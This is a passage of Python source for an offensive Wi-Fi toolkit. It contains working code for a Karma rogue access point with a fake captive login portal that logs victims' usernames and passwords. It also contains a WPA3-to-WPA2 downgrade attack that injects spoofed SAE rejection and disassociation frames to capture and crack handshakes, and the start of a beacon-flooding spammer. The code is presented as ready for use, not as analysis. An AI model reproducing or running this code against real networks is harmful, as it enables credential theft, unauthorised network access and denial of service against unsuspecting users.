    print(f"  [2] Full AP + open portal (device gets IP, traffic can be seen)")
    portal_ch = safe_input("  [1/2, default=1]: ").strip() or "1"
    use_portal = portal_ch == "2"

    if use_portal:
        all_ifaces = [i.strip() for i in
                      run("iw dev | awk '/Interface/{print $2}'").stdout.splitlines()
                      if i.strip()]
        ap_iface = next((i for i in all_ifaces if "mon" not in i), None)
        if not ap_iface:
            print(f"\n  [!] Full AP mode needs a second wireless interface.")
            print(f"  [!] Falling back to probe-response-only mode.")
            use_portal = False

    if safe_input("\n  Start Karma attack? [y/N]: ").strip().lower() != "y":
        return

    # ── State ─────────────────────────────────────────────────────────────────
    stop_karma  = threading.Event()
    karma_lock  = threading.Lock()
    responded   = {}    # mac → {ssid → count}
    associated  = {}    # mac → {ssid, time, ip (if portal)}
    total_probes    = [0]
    total_responses = [0]
    cred_log    = "/tmp/wifi_captures/karma_creds.log"
    creds       = []
    cred_lock   = threading.Lock()
    ensure_dir(CAPTURE_DIR)

    # Our fake AP identity — randomised per session
    karma_mac = "02:" + ":".join(f"{random.randint(0,255):02x}" for _ in range(5))

    # ── Probe response builder ─────────────────────────────────────────────────
    def build_probe_response(dst_mac: str, ssid: str, channel: int) -> object:
        """
        Craft a convincing Dot11ProbeResp that mirrors what a real open AP sends.
        Includes: SSID IE, Supported Rates IE, DSSS Channel IE, Extended Rates IE,
        and a fake capability field advertising infrastructure + ESS.
        """
        # Build IE chain
        rates_basic = b'\x82\x84\x8b\x96'           # 1,2,5.5,11 Mbps (basic)
        rates_ext   = b'\x0c\x12\x18\x24\x30\x48\x60\x6c'  # 6..54 Mbps
        ts = int(time.time() * 1e6) & 0xFFFFFFFFFFFFFFFF

        pkt = (
            RadioTap() /
            Dot11(
                type=0, subtype=5,          # Management / Probe Response
                addr1=dst_mac,              # destination (the probing device)
                addr2=karma_mac,            # source (our fake AP)
                addr3=karma_mac,            # BSSID
                SC=random.randint(0, 4095) << 4
            ) /
            Dot11Beacon(
                timestamp=ts,
                beacon_interval=100,
                cap=0x0431               # ESS + Short Preamble + Short Slot
            ) /
            Dot11Elt(ID=0, info=ssid.encode("utf-8", errors="replace")) /   # SSID
            Dot11Elt(ID=1, info=rates_basic) /                              # Supported Rates
            Dot11Elt(ID=3, info=bytes([channel])) /                         # DSSS Channel
            Dot11Elt(ID=50, info=rates_ext)                                 # Extended Rates
        )
        return pkt

    # ── Packet handler ─────────────────────────────────────────────────────────
    def on_pkt(pkt):
        if not pkt.haslayer(Dot11ProbeReq):
            return
        src = (pkt[Dot11].addr2 or "").lower()
        if not src or src == "ff:ff:ff:ff:ff:ff":
            return

        total_probes[0] += 1

        # Skip privacy-mode MACs (locally administered bit = random MAC)
        first_octet = int(src.split(":")[0], 16) if src else 0
        if skip_rand and (first_octet & 0x02):
            return

        try:
            ssid = pkt[Dot11Elt].info.decode("utf-8", errors="replace").strip()
        except Exception:
            ssid = ""

        if not ssid:   # wildcard probe — skip, too noisy
            return

        # Apply SSID filter
        if ssid_filter is not None and ssid.lower() not in ssid_filter:
            return

        # Rate-limit: don't respond to same mac+ssid more than once per 10s
        now = time.time()
        with karma_lock:
            if src not in responded:
                responded[src] = {}
            last_t = responded[src].get(ssid, 0)
            if now - last_t < 10:
                return
            responded[src][ssid] = now

        # Get channel from pkt or current_chan
        ch = get_channel_from_pkt(pkt) or current_chan or 6

        # Send probe response
        resp = build_probe_response(src, ssid, ch)
        try:
            sendp(resp, iface=iface, verbose=False, count=3)   # 3x for reliability
            total_responses[0] += 1
            with karma_lock:
                if src not in associated:
                    associated[src] = {"ssid": ssid,
                                       "time": datetime.now().strftime("%H:%M:%S"),
                                       "vendor": get_vendor(src),
                                       "signal": getattr(pkt, "dBm_AntSignal", None)}
        except Exception:
            pass

    # ── Display thread ─────────────────────────────────────────────────────────
    def display():
        while not stop_karma.is_set():
            clear()
            print(f"  ╔══════════════════════════════════════════════════════════════╗")
            print(f"  ║   KARMA ATTACK RUNNING  |  {datetime.now().strftime('%H:%M:%S'):<34}║")
            print(f"  ╚══════════════════════════════════════════════════════════════╝")
            print(f"  Our MAC     : {karma_mac}")
            print(f"  Mode        : {'Promiscuous' if ssid_filter is None else f'Filtered ({len(ssid_filter)} SSIDs)'}")
            print(f"  Skip RandMAC: {'yes' if skip_rand else 'no'}")
            print(f"  Probes seen : {total_probes[0]}")
            print(f"  Responses   : {total_responses[0]}")

            with karma_lock:
                assoc_snap = dict(associated)
                resp_snap  = dict(responded)

            print(f"\n  ── DEVICES THAT RESPONDED ({len(assoc_snap)}) ──────────────────────────────")
            if not assoc_snap:
                print(f"  Listening for probe requests...")
            else:
                print(f"  {'MAC':<19} {'SSID MATCHED':<28} {'VENDOR':<20} {'PWR':>4}  {'TIME'}")
                print("  " + "─" * 82)
                for mac, info in sorted(assoc_snap.items(),
                                        key=lambda x: x[1]["time"], reverse=True)[:20]:
                    sig = str(info.get("signal") or "N/A")
                    print(f"  {mac:<19} {info['ssid'][:27]:<28} "
                          f"{info.get('vendor','?')[:19]:<20} {sig:>4}  {info['time']}")

            # Show all unique SSIDs being probed across all devices
            all_ssids = {}
            for mac, ssid_times in resp_snap.items():
                for ssid in ssid_times:
                    all_ssids[ssid] = all_ssids.get(ssid, 0) + 1
            if all_ssids:
                print(f"\n  ── TOP PROBED SSIDs ─────────────────────────────────────────────")
                for ssid, cnt in sorted(all_ssids.items(), key=lambda x: x[1], reverse=True)[:10]:
                    bar = "█" * min(cnt, 30)
                    print(f"  {ssid[:32]:<33} {cnt:>4}  {bar}")

            if use_portal:
                with cred_lock:
                    cr = list(creds)
                print(f"\n  ── CAPTURED CREDENTIALS ({len(cr)}) ──────────────────────────────────")
                for e in cr[-8:]:
                    print(f"  [{e['time']}]  {e['ip']}  user={e['user']!r}  pass={e['pass']!r}")

            print(f"\n  Ctrl+C to stop")
            time.sleep(1.5)

    # ── Start sniff thread ────────────────────────────────────────────────────
    def _sniff():
        try:
            sniff(iface=iface, prn=on_pkt, store=False,
                  stop_filter=lambda _: stop_karma.is_set())
        except Exception:
            pass

    sniff_th = threading.Thread(target=_sniff, daemon=True)
    sniff_th.start()
    threading.Thread(target=display, daemon=True).start()

    # ── Optional full AP with captive portal ──────────────────────────────────
    if use_portal:
        # Pick first SSID from filter or use generic
        ap_ssid = (list(ssid_filter)[0] if ssid_filter else "Free WiFi")
        print(f"\n  [*] Spinning up real AP: {ap_ssid}  on {ap_iface}")
        _karma_hostapd_start(ap_iface, ap_ssid, iface, creds, cred_lock,
                             cred_log, stop_karma)

    try:
        while not stop_karma.is_set():
            time.sleep(0.3)
    except KeyboardInterrupt:
        pass
    finally:
        stop_karma.set()
        time.sleep(0.5)

    clear()
    with karma_lock:
        total_assoc = len(associated)
    print(f"\n  [✓] Karma attack stopped.")
    print(f"  Total probes seen    : {total_probes[0]}")
    print(f"  Total responses sent : {total_responses[0]}")
    print(f"  Devices that matched : {total_assoc}")
    if use_portal:
        with cred_lock:
            print(f"  Credentials captured : {len(creds)}")
    press_enter()


def _karma_hostapd_start(ap_iface, ssid, mon_iface, creds, cred_lock,
                          cred_log, stop_event_ref):
    """
    Spin up hostapd (open, no password) + dnsmasq + captive portal HTTP server
    for the Karma AP. Runs in background threads.
    """
    import http.server
    ensure_dir(EVIL_TWIN_DIR)
    ap_ip = "10.0.0.1"

    hconf = f"""interface={ap_iface}
driver=nl80211
ssid={ssid}
hw_mode=g
channel=6
macaddr_acl=0
auth_algs=1
wpa=0
ignore_broadcast_ssid=0
"""
    dconf = f"""interface={ap_iface}
dhcp-range=10.0.0.10,10.0.0.100,255.255.255.0,1h
dhcp-option=3,{ap_ip}
dhcp-option=6,{ap_ip}
address=/#/{ap_ip}
listen-address={ap_ip}
bind-interfaces
"""
    with open(f"{EVIL_TWIN_DIR}/karma_hostapd.conf", "w") as f:
        f.write(hconf)
    with open(f"{EVIL_TWIN_DIR}/karma_dnsmasq.conf", "w") as f:
        f.write(dconf)

    run(f"ip link set {ap_iface} up")
    run(f"ip addr flush dev {ap_iface}")
    run(f"ip addr add {ap_ip}/24 dev {ap_iface}")
    run("echo 1 > /proc/sys/net/ipv4/ip_forward")
    run(f"iptables -t nat -A PREROUTING -i {ap_iface} -p tcp --dport 80 -j DNAT --to {ap_ip}:80")

    portal_html = f"""<!DOCTYPE html><html><head><meta charset="utf-8">
<title>{ssid} — Login</title>
<style>body{{font-family:Arial,sans-serif;background:#1a1a2e;display:flex;
justify-content:center;align-items:center;height:100vh;margin:0}}
.box{{background:#16213e;color:#eee;padding:40px;border-radius:16px;
min-width:320px;text-align:center;box-shadow:0 8px 32px rgba(0,0,0,0.5)}}
h2{{color:#e94560;margin-bottom:4px}}p{{color:#aaa;font-size:13px;margin:0 0 20px}}
input{{width:100%;padding:12px;margin:6px 0;border:1px solid #444;
border-radius:8px;background:#0f3460;color:#fff;font-size:14px;box-sizing:border-box}}
button{{width:100%;padding:13px;background:#e94560;color:#fff;border:none;
border-radius:8px;font-size:15px;cursor:pointer;margin-top:6px}}
button:hover{{background:#c73652}}</style></head>
<body><div class="box"><div style="font-size:40px">📶</div>
<h2>{ssid}</h2><p>Sign in to continue</p>
<form method="POST" action="/login">
<input type="text" name="username" placeholder="Email or username" required>
<input type="password" name="password" placeholder="Password" required>
<button>Connect to WiFi</button></form></div></body></html>"""

    ok_html = """<!DOCTYPE html><html><head><meta charset="utf-8"><title>Connected</title>
<style>body{font-family:Arial;display:flex;justify-content:center;align-items:center;
height:100vh;background:#1a1a2e}
.b{background:#16213e;color:#eee;padding:40px;border-radius:16px;text-align:center}
h2{color:#4ecca3}</style></head>
<body><div class="b"><div style="font-size:48px">✓</div>
<h2>Connected!</h2><p style="color:#aaa">You may now browse the internet.</p>
</div></body></html>"""

    class KarmaPortal(http.server.BaseHTTPRequestHandler):
        def log_message(self, *a): pass
        def do_GET(self):
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(portal_html.encode())
        def do_POST(self):
            ln  = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(ln).decode("utf-8", errors="replace")
            p   = urllib.parse.parse_qs(body)
            user = p.get("username", [""])[0]
            pw   = p.get("password",  [""])[0]
            ip   = self.client_address[0]
            ts   = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            entry = {"time": ts, "ip": ip, "user": user, "pass": pw}
            with cred_lock:
                creds.append(entry)
            with open(cred_log, "a") as cf:
                cf.write(json.dumps(entry) + "\n")
            print(f"\n  [★] KARMA CRED: {ip}  user={user!r}  pass={pw!r}")
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(ok_html.encode())

    def _run_portal():
        try:
            srv = http.server.HTTPServer((ap_ip, 80), KarmaPortal)
            srv.timeout = 1
            while not stop_event_ref.is_set():
                srv.handle_request()
        except Exception:
            pass

    def _run_ap():
        procs = []
        try:
            hp = subprocess.Popen(f"hostapd {EVIL_TWIN_DIR}/karma_hostapd.conf",
                                  shell=True, stdout=subprocess.DEVNULL,
                                  stderr=subprocess.DEVNULL)
            procs.append(hp)
            time.sleep(2)
            dm = subprocess.Popen(
                f"dnsmasq -C {EVIL_TWIN_DIR}/karma_dnsmasq.conf --no-daemon",
                shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            procs.append(dm)
            while not stop_event_ref.is_set():
                time.sleep(1)
        finally:
            for p in procs:
                try: p.terminate()
                except Exception: pass
            run("pkill -f karma_hostapd")
            run("pkill -f karma_dnsmasq")
            run(f"ip addr flush dev {ap_iface}")
            run("iptables -t nat -F")
            run("echo 0 > /proc/sys/net/ipv4/ip_forward")

    threading.Thread(target=_run_ap,     daemon=True).start()
    threading.Thread(target=_run_portal, daemon=True).start()


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: WPA3 DOWNGRADE ATTACK
#
#  WPA3-SAE (Simultaneous Authentication of Equals) is resistant to offline
#  dictionary attacks because it uses a Dragonfly handshake instead of a
#  shared PSK hash. However, many APs run in "transition mode" — advertising
#  both WPA2-PSK and WPA3-SAE to maintain backwards compatibility.
#
#  The downgrade attack works by:
#    1. Detecting that the target AP is in WPA2/WPA3 transition mode
#       (RSN IE contains AKM suite 00-0F-AC:8 for SAE alongside 00-0F-AC:2 for PSK)
#    2. Jamming / dropping SAE authentication frames from the client
#       so the AP and client cannot complete the SAE handshake
#    3. The client falls back to WPA2-PSK (4-way handshake)
#    4. We capture the resulting WPA2-EAPOL handshake normally
#
#  Frame-level implementation:
#    • Monitor for Dot11Auth frames with algorithm=3 (SAE = Simultaneous Auth)
#    • Send crafted Dot11Auth Commit rejection frames (status 77 = SAE failure)
#      to both the AP and the client to abort the SAE exchange
#    • Optionally send a deauth to accelerate the fallback
#    • Monitor for the resulting WPA2 4-way handshake
#
#  Detection of WPA3 transition mode:
#    • Parse RSN IE (tag 48) from beacon frames
#    • Check AKM suite list for OUI 00-0F-AC type 8 (SAE)
#    • Confirm type 2 (PSK) is also present → transition mode confirmed
#
#  Limitations:
#    • Only works against transition mode — WPA3-only APs cannot be downgraded
#    • Some enterprise implementations detect and block this
#    • Client must attempt to connect during the attack window
#
#  Dependencies: scapy (already imported), aircrack-ng (already required)
# ══════════════════════════════════════════════════════════════════════════════

from scapy.all import Dot11Auth, Dot11Disas

def _parse_rsn_ie(beacon_pkt) -> dict:
    """
    Deep-parse the RSN Information Element (tag 48) from a beacon.
    Returns dict with:
      akm_suites: list of (OUI_hex, type_int) tuples
      has_wpa3_sae: bool  (AKM type 8)
      has_wpa2_psk: bool  (AKM type 2)
      has_wpa3_owe: bool  (AKM type 18)
      transition_mode: bool  (both SAE and PSK present)
      group_cipher: str
      pairwise_ciphers: list of str
      mfp_required: bool  (Management Frame Protection Required)
      mfp_capable:  bool
      raw_hex: str
    """
    result = {
        "akm_suites": [], "has_wpa3_sae": False, "has_wpa2_psk": False,
        "has_wpa3_owe": False, "transition_mode": False,
        "group_cipher": "", "pairwise_ciphers": [], "mfp_required": False,
        "mfp_capable": False, "raw_hex": "",
    }
    try:
        elt = beacon_pkt[Dot11Elt]
        while isinstance(elt, Dot11Elt):
            if elt.ID == 48:   # RSN IE
                data = bytes(elt.info)
                result["raw_hex"] = data.hex()
                if len(data) < 4:
                    break
                off = 2   # skip Version (2 bytes)

                # Group Cipher Suite (4 bytes): OUI (3) + type (1)
                if off + 4 > len(data): break
                gc_type = data[off + 3]
                result["group_cipher"] = _cipher_suite_name(gc_type)
                off += 4

                # Pairwise Cipher Suites
                if off + 2 > len(data): break
                pc_cnt = int.from_bytes(data[off:off+2], "little"); off += 2
                for _ in range(pc_cnt):
                    if off + 4 > len(data): break
                    pc_type = data[off + 3]
                    result["pairwise_ciphers"].append(_cipher_suite_name(pc_type))
                    off += 4

                # AKM Suites
                if off + 2 > len(data): break
                akm_cnt = int.from_bytes(data[off:off+2], "little"); off += 2
                for _ in range(akm_cnt):
                    if off + 4 > len(data): break
                    oui_hex = data[off:off+3].hex()
                    akm_type = data[off + 3]
                    result["akm_suites"].append((oui_hex, akm_type))
                    if oui_hex == "000fac":
                        if akm_type == 2:  result["has_wpa2_psk"]  = True
                        if akm_type == 8:  result["has_wpa3_sae"]  = True
                        if akm_type == 18: result["has_wpa3_owe"]  = True
                    off += 4

                # RSN Capabilities (2 bytes)
                if off + 2 <= len(data):
                    caps = int.from_bytes(data[off:off+2], "little")
                    result["mfp_required"] = bool(caps & (1 << 6))
                    result["mfp_capable"]  = bool(caps & (1 << 7))

                result["transition_mode"] = (result["has_wpa3_sae"] and
                                              result["has_wpa2_psk"])
                break
            elt = elt.payload
    except Exception:
        pass
    return result


def _cipher_suite_name(t: int) -> str:
    return {0: "Use Group", 1: "WEP-40", 2: "TKIP", 3: "WRAP",
            4: "CCMP-128", 5: "WEP-104", 6: "BIP-CMAC-128",
            8: "GCMP-128", 9: "GCMP-256", 10: "CCMP-256",
            11: "BIP-GMAC-128", 12: "BIP-GMAC-256", 13: "BIP-CMAC-256"
            }.get(t, f"Unknown({t})")


def wpa3_downgrade_attack(iface, target):
    """
    WPA3 → WPA2 downgrade attack.
    Detects transition mode, jams SAE auth frames, captures WPA2 handshake.
    """
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    enc     = target["enc"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   WPA3 DOWNGRADE ATTACK — SAE → WPA2-PSK FORCED FALLBACK     ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  Target   : {ssid}  ({bssid})")
    print(f"  Channel  : {channel}")
    print(f"  Detected : {enc}\n")

    set_channel(iface, channel)
    time.sleep(0.4)

    # ── Phase 1: Deep RSN IE inspection ──────────────────────────────────────
    print(f"  ── PHASE 1: RSN IE ANALYSIS ────────────────────────────────────")
    print(f"  [*] Capturing beacons from {bssid} for RSN IE inspection...")

    rsn_info  = [None]
    rsn_found = threading.Event()
    scan_stop = threading.Event()

    def on_beacon(pkt):
        if not pkt.haslayer(Dot11Beacon):
            return
        if (pkt[Dot11].addr3 or "").lower() != bssid.lower():
            return
        info = _parse_rsn_ie(pkt)
        rsn_info[0] = info
        rsn_found.set()

    threading.Thread(
        target=lambda: sniff(iface=iface, prn=on_beacon, store=False,
                             stop_filter=lambda _: scan_stop.is_set()),
        daemon=True
    ).start()

    rsn_found.wait(timeout=15)
    scan_stop.set()
    time.sleep(0.3)

    rsn = rsn_info[0]
    if rsn is None:
        print(f"  [!] No beacon received from {bssid} on CH{channel}.")
        print(f"  [!] Check that you are locked to the correct channel.")
        press_enter(); return

    # Display RSN analysis
    print(f"\n  RSN IE Analysis:")
    print(f"  Raw hex       : {rsn['raw_hex'][:48]}{'...' if len(rsn['raw_hex'])>48 else ''}")
    print(f"  Group cipher  : {rsn['group_cipher']}")
    print(f"  Pairwise      : {', '.join(rsn['pairwise_ciphers']) or 'none'}")
    print(f"  AKM suites    :")
    for oui, t in rsn["akm_suites"]:
        names = {"000fac": {2:"WPA2-PSK",4:"WPA2-FT-PSK",6:"WPA2-PSK-SHA256",
                             8:"WPA3-SAE",9:"WPA3-FT-SAE",18:"OWE"}}
        name = names.get(oui, {}).get(t, f"OUI:{oui} type:{t}")
        print(f"    00-{oui[0:2]}-{oui[2:4]}-{oui[4:6]}:{t:02X}  →  {name}")
    print(f"  MFP Required  : {'YES — deauth jamming may not work' if rsn['mfp_required'] else 'No'}")
    print(f"  MFP Capable   : {'Yes' if rsn['mfp_capable'] else 'No'}")
    print(f"  WPA3-SAE      : {'✓ PRESENT' if rsn['has_wpa3_sae'] else '✗'}")
    print(f"  WPA2-PSK      : {'✓ PRESENT' if rsn['has_wpa2_psk'] else '✗'}")
    print(f"  TRANSITION MODE: {'✓ CONFIRMED — downgrade possible' if rsn['transition_mode'] else '✗ NOT detected'}")

    if not rsn["has_wpa3_sae"]:
        print(f"\n  [!] No SAE AKM detected. This AP does not advertise WPA3.")
        print(f"  [!] If you see 'WPA3' in the scan but not here, the AP may use")
        print(f"      a non-standard advertisement. You can still try [force mode].")
        force = safe_input("\n  Force attack anyway? [y/N]: ").strip().lower()
        if force != "y":
            press_enter(); return

    if not rsn["transition_mode"] and rsn["has_wpa3_sae"]:
        print(f"\n  [!] AP advertises WPA3-SAE ONLY (no WPA2-PSK).")
        print(f"  [!] Full downgrade is not possible — the AP won't fall back.")
        print(f"  [!] However, we can still jam the SAE exchange to cause")
        print(f"      repeated disconnection (denial-of-service against WPA3 auth).")
        safe_input("\n  Press Enter to continue as DoS-only mode...")

    print(f"\n  ── PHASE 2: SAE JAMMING ENGINE ─────────────────────────────────")
    print(f"  [*] Strategy: intercept SAE Auth Commit/Confirm frames, inject")
    print(f"      rejection replies (status 77 = Finite Cyclic Group Not Supported)")
    print(f"      and (status 1 = Unspecified Failure) to abort SAE handshake.")
    print(f"  [*] Simultaneously send WPA2 deauth to encourage fallback.\n")

    if rsn["mfp_required"]:
        print(f"  [!] WARNING: MFP Required — management frames are protected.")
        print(f"      Plain deauth frames will be dropped by the AP.")
        print(f"      SAE commit rejection frames (auth frames) are NOT protected")
        print(f"      under 802.11w — our SAE jamming still works.\n")

    if safe_input("  Start downgrade attack? [y/N]: ").strip().lower() != "y":
        return

    # ── Phase 2: SAE jamming + WPA2 handshake capture ────────────────────────
    stop_dg    = threading.Event()
    dg_lock    = threading.Lock()
    stats      = {
        "sae_commits_seen":   0,
        "sae_confirms_seen":  0,
        "reject_frames_sent": 0,
        "deauth_sent":        0,
        "eapol_captured":     0,
        "fallback_detected":  False,
    }
    eapol_pkts = []
    all_pkts   = []
    hs_done    = threading.Event()
    ensure_dir(CAPTURE_DIR)
    capfile = cap_path(ssid, bssid)

    # Build SAE rejection frame — pretend to be the AP rejecting the client's commit
    def build_sae_reject(dst_mac: str, src_mac: str, status: int) -> object:
        """
        Craft a Dot11Auth frame with algorithm=3 (SAE), transaction sequence
        matching a commit reply, and a rejection status code.
        Status 77 = WLAN_STATUS_ANTI_CLOGGING_TOKEN_REQUIRED (breaks many clients)
        Status  1 = WLAN_STATUS_UNSPECIFIED_FAILURE
        Status 76 = WLAN_STATUS_UNKNOWN_AUTH_TRANSACTION
        """
        return (
            RadioTap() /
            Dot11(
                type=0, subtype=11,       # Management / Authentication
                addr1=dst_mac,
                addr2=bssid,              # spoof as AP
                addr3=bssid,
                SC=random.randint(0, 4095) << 4,
            ) /
            Dot11Auth(
                algo=3,                   # SAE
                seqnum=2,                 # commit response
                status=status,
            )
        )

    def build_disassoc(dst_mac: str) -> object:
        """Disassociation frame (reason 2 = Previous auth no longer valid)."""
        return (
            RadioTap() /
            Dot11(type=0, subtype=10,
                  addr1=dst_mac, addr2=bssid, addr3=bssid,
                  SC=random.randint(0, 4095) << 4) /
            Dot11Disas(reason=2)
        )

    def on_pkt_dg(pkt):
        if not pkt.haslayer(Dot11):
            return
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        bl = bssid.lower()

        with dg_lock:
            all_pkts.append(pkt)

        # ── Detect SAE auth frames ────────────────────────────────────────────
        if pkt.haslayer(Dot11Auth):
            algo   = pkt[Dot11Auth].algo
            seqnum = pkt[Dot11Auth].seqnum

            if algo == 3:   # SAE
                if seqnum == 1:    # Client → AP: SAE Commit
                    with dg_lock:
                        stats["sae_commits_seen"] += 1
                    client_mac = a2 if a1 == bl else a1
                    # Send rejection replies
                    for status_code in [77, 1, 76]:
                        rej = build_sae_reject(client_mac, bssid, status_code)
                        try:
                            sendp(rej, iface=iface, verbose=False, count=2)
                            with dg_lock:
                                stats["reject_frames_sent"] += 2
                        except Exception:
                            pass
                    # Also send disassoc to force full reconnect
                    if not rsn["mfp_required"]:
                        try:
                            sendp(build_disassoc(client_mac), iface=iface,
                                  verbose=False, count=2)
                        except Exception:
                            pass

                elif seqnum == 2:  # Confirm phase
                    with dg_lock:
                        stats["sae_confirms_seen"] += 1

        # ── Detect WPA2 fallback (EAPOL 4-way handshake) ─────────────────────
        if pkt.haslayer(EAPOL) and bl in (a1, a2):
            with dg_lock:
                eapol_pkts.append(pkt)
                stats["eapol_captured"] += 1
                if not stats["fallback_detected"]:
                    stats["fallback_detected"] = True
                    print(f"\n  [★] WPA2 EAPOL DETECTED — CLIENT FELL BACK TO WPA2-PSK!")
            if len(eapol_pkts) >= 4:
                hs_done.set()

    # Sniff thread
    threading.Thread(
        target=lambda: sniff(iface=iface, prn=on_pkt_dg, store=False,
                             stop_filter=lambda _: stop_dg.is_set()),
        daemon=True
    ).start()

    # Background deauth thread (non-MFP assist)
    def deauth_assist():
        while not stop_dg.is_set() and not hs_done.is_set():
            if not rsn["mfp_required"]:
                send_deauth_burst(iface, bssid, "ff:ff:ff:ff:ff:ff", count=1)
                with dg_lock:
                    stats["deauth_sent"] += 2
            time.sleep(3)   # gentle — we rely on SAE rejection primarily

    threading.Thread(target=deauth_assist, daemon=True).start()

    # Display loop
    def display_dg():
        spin = ["|", "/", "─", "\\"]
        frame = [0]
        while not stop_dg.is_set():
            with dg_lock:
                s = dict(stats)
            sp = spin[frame[0] % 4]; frame[0] += 1
            print(f"\r  {sp}  SAE Commits:{s['sae_commits_seen']:>4}  "
                  f"Confirms:{s['sae_confirms_seen']:>3}  "
                  f"Rejections sent:{s['reject_frames_sent']:>4}  "
                  f"Deauth:{s['deauth_sent']:>3}  "
                  f"EAPOL:{s['eapol_captured']:>2}  "
                  f"{'★ FALLBACK!' if s['fallback_detected'] else ''}   ",
                  end="", flush=True)
            time.sleep(0.5)

    threading.Thread(target=display_dg, daemon=True).start()

    print(f"  [*] Jamming SAE exchange — waiting for WPA2 fallback...  Ctrl+C to stop\n")
    timeout = safe_int("  Timeout seconds (default 120): ", default=120)

    try:
        hs_done.wait(timeout=timeout)
    except KeyboardInterrupt:
        pass
    finally:
        stop_dg.set()
        time.sleep(0.6)

    print(f"\n")
    with dg_lock:
        s = dict(stats)
        pkts_copy  = list(all_pkts)
        ep_copy    = list(eapol_pkts)

    print(f"  ── RESULTS ─────────────────────────────────────────────────────")
    print(f"  SAE Commits intercepted : {s['sae_commits_seen']}")
    print(f"  SAE Confirms intercepted: {s['sae_confirms_seen']}")
    print(f"  Rejection frames sent   : {s['reject_frames_sent']}")
    print(f"  Deauth frames sent      : {s['deauth_sent']}")
    print(f"  EAPOL packets captured  : {s['eapol_captured']}")
    print(f"  WPA2 Fallback detected  : {'★ YES' if s['fallback_detected'] else '✗ No'}")

    if ep_copy:
        # Deduplicate and save
        seen_ids  = set()
        save_pkts = []
        for p in pkts_copy:
            if id(p) not in seen_ids:
                seen_ids.add(id(p))
                save_pkts.append(p)
        wrpcap(capfile, save_pkts)
        with lock:
            handshakes.add(bssid)
        print(f"\n  [✓] Handshake saved: {capfile}  ({len(save_pkts)} pkts)")
        print(f"  [*] Validating...")
        valid, reason = validate_capture(capfile, bssid)
        print(f"  {'[✓]' if valid else '[!]'} {reason}")
        if valid and safe_input("\n  Crack now? [y/N]: ").strip().lower() == "y":
            crack_handshake(capfile, bssid, ssid)
        else:
            press_enter()
    else:
        print(f"\n  [✗] No WPA2 EAPOL captured.")
        if not s["sae_commits_seen"]:
            print(f"  No SAE frames seen — no client attempted to connect during the window.")
            print(f"  Tips:")
            print(f"    • Wait for an existing client to reconnect naturally")
            print(f"    • Run deauth first [option 3] to force reconnection attempts")
            print(f"    • Ensure you are locked to CH{channel}")
        elif s["sae_commits_seen"] and not s["fallback_detected"]:
            print(f"  SAE commits were intercepted but client did not fall back.")
            print(f"  The client may be WPA3-only (no WPA2 fallback capability)")
            print(f"  or the AP enforces WPA3 despite transition-mode advertisement.")
        press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  BEACON ENGINE — 4 modes
#  [23] Beacon Spammer  — flood air with hundreds of fake SSIDs
#  [24] Beacon Cloner   — replicate a real AP's beacon exactly byte-for-byte
#  [25] Beacon Jammer   — suppress a specific AP's beacons to make it vanish
#  [26] Beacon Fuzzer   — malformed beacons to crash/test client drivers
# ══════════════════════════════════════════════════════════════════════════════

# ── [23] BEACON SPAMMER ───────────────────────────────────────────────────────
# Generates hundreds of fake APs simultaneously. Each AP gets its own thread,
# its own random BSSID, and sends beacons at the real 100ms interval.
# Modes: random garbage SSIDs, wordlist, or custom list.
# Effect: floods wifi scanner apps, masks real APs, causes DoS on wifi chips
# that try to maintain a scan table with hundreds of entries.

def _make_beacon(ssid: str, bssid: str, channel: int,
                 enc: str = "WPA2") -> object:
    """Build a realistic 802.11 beacon frame."""
    # Capability: ESS + Privacy
    cap = 0x0431 if enc != "OPEN" else 0x0421

    dot11 = Dot11(type=0, subtype=8,
                  addr1="ff:ff:ff:ff:ff:ff",
                  addr2=bssid, addr3=bssid)
    beacon = Dot11Beacon(cap=cap)

    # Core IEs
    elt  = Dot11Elt(ID=0,  info=ssid.encode("utf-8", errors="replace"))  # SSID
    elt /= Dot11Elt(ID=1,  info=b'\x82\x84\x8b\x96\x24\x30\x48\x6c')    # Rates
    elt /= Dot11Elt(ID=3,  info=bytes([channel]))                         # DS channel
    elt /= Dot11Elt(ID=5,  info=b'\x00\x01\x00\x00\x00')                 # TIM

    if enc == "WPA2":
        # Minimal RSN IE for WPA2-PSK
        rsn = (b'\x01\x00'                    # RSN version
               b'\x00\x0f\xac\x04'            # Group: CCMP
               b'\x01\x00\x00\x0f\xac\x04'   # Pairwise: CCMP
               b'\x01\x00\x00\x0f\xac\x02'   # AKM: PSK
               b'\x0c\x00')                   # RSN caps
        elt /= Dot11Elt(ID=48, info=rsn)
    elif enc == "WPA":
        wpa_ie = b'\x00\x50\xf2\x01\x01\x00\x00\x50\xf2\x02\x01\x00\x00\x50\xf2\x02\x01\x00\x00\x50\xf2\x02'
        elt /= Dot11Elt(ID=221, info=wpa_ie)

    return RadioTap() / dot11 / beacon / elt


def beacon_spammer(iface):
    clear()
    print(f"\n  ╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   BEACON SPAMMER — FAKE AP FLOOD                             ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\n")
    print(f"  SSID source:")
    print(f"  [1] Random gibberish (max chaos)")
    print(f"  [2] Themed list     (funny/troll SSIDs)")
    print(f"  [3] Custom list     (you provide)")
    print(f"  [4] Wordlist file\n")

    src = safe_input("  Source [1-4, default=2]: ").strip() or "2"

    TROLL_SSIDS = [
        "FBI Surveillance Van", "FBI Surveillance Van 2",
        "NSA_Mobile_Unit_3", "CIA Field Op",
        "Definitely Not A Trap", "Free WiFi (Click Here)",
        "Virus Detected", "Your Device Is Compromised",
        "Neighbor's WiFi", "Not Your WiFi",
        "Pretty Fly For A WiFi", "Tell My WiFi Love Her",
        "The Password Is Password", "Abraham Linksys",
